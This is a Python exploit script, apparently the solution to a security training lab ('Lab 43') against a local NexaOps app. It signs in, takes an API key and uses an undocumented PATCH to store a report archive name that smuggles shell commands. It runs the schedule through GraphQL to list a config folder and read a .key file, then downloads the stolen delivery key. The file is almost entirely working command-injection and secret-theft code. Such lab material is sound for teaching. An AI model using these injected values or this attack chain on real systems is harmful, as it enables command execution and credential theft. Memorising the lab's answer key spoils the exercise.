#!/usr/bin/env python3
"""Lab 43 solution: a report schedule patched, run and collected.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, finds the PATCH that OPTIONS shows on a report
schedule, stores an archive name that redirects a command's output into the export folder, runs the schedule
through the ops console GraphQL, and downloads the file the command wrote. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None, content_type: str | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if content_type:
        request.add_header("Content-Type", content_type)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, exc.read()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The documented list: schedule ids and their archive names.
    status, _, body = call("GET", f"{base}/api/v2/reports/schedules", key)
    if status != 200:
        fail(f"listing schedules failed: {status}")
    schedule = next(item for item in json.loads(body)["items"] if item["owner"] == "marcus.chen")
    sid, original = schedule["id"], schedule["archiveName"]
    print(f"[+] schedule {sid} writes {original}")

    # 2. The way in: OPTIONS lists a PATCH the API reference does not.
    status, headers, _ = call("OPTIONS", f"{base}/api/v2/reports/schedules/{sid}", key)
    allowed = {m.strip() for m in (headers.get("Allow") or "").split(",")}
    if "PATCH" not in allowed:
        fail(f"no PATCH on the schedule (Allow: {headers.get('Allow')})")
    print(f"[+] OPTIONS {sid}: Allow: {headers.get('Allow')}")

    def run_with(archive_name: str, output_file: str) -> bytes:
        # 3. Store the archive name (JSON merge patch only), 4. run it from the ops console, 5. download.
        patch = json.dumps({"archiveName": archive_name}).encode()
        status, _, body = call("PATCH", f"{base}/api/v2/reports/schedules/{sid}", key, patch,
                               "application/merge-patch+json")
        if status != 200:
            fail(f"PATCH refused ({status}): {body.decode(errors='replace')}")
        query = {"query": "mutation($id: ID!) { runReportSchedule(id: $id) { status } }", "variables": {"id": sid}}
        status, _, body = call("POST", f"{base}/graphql", key, json.dumps(query).encode(), "application/json")
        result = json.loads(body)
        if status != 200 or result.get("errors"):
            fail(f"runReportSchedule failed: {body.decode(errors='replace')}")
        status, _, body = call("GET", f"{base}/api/v2/reports/exports/{output_file}", key)
        if status != 200:
            fail(f"{output_file} was not written ({status})")
        return body

    listing = run_with("a.tar.gz -C ../reports . ; ls ../conf > conf.txt ; #.tar.gz", "conf.txt").decode()
    print(f"[+] ../conf holds: {' '.join(listing.split())}")
    key_file = next((name for name in listing.split() if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in ../conf")
    secret = run_with(f"a.tar.gz -C ../reports . ; cat ../conf/{key_file} > delivery.txt ; #.tar.gz",
                      "delivery.txt").decode().strip()
    if not re.fullmatch(r"rdk-[0-9a-f]{24}", secret):
        fail(f"unexpected content: {secret!r}")
    # Leave the schedule as it was.
    call("PATCH", f"{base}/api/v2/reports/schedules/{sid}", key, json.dumps({"archiveName": original}).encode(),
         "application/merge-patch+json")
    print(f"[+] report delivery key: {secret}")


if __name__ == "__main__":
    main()
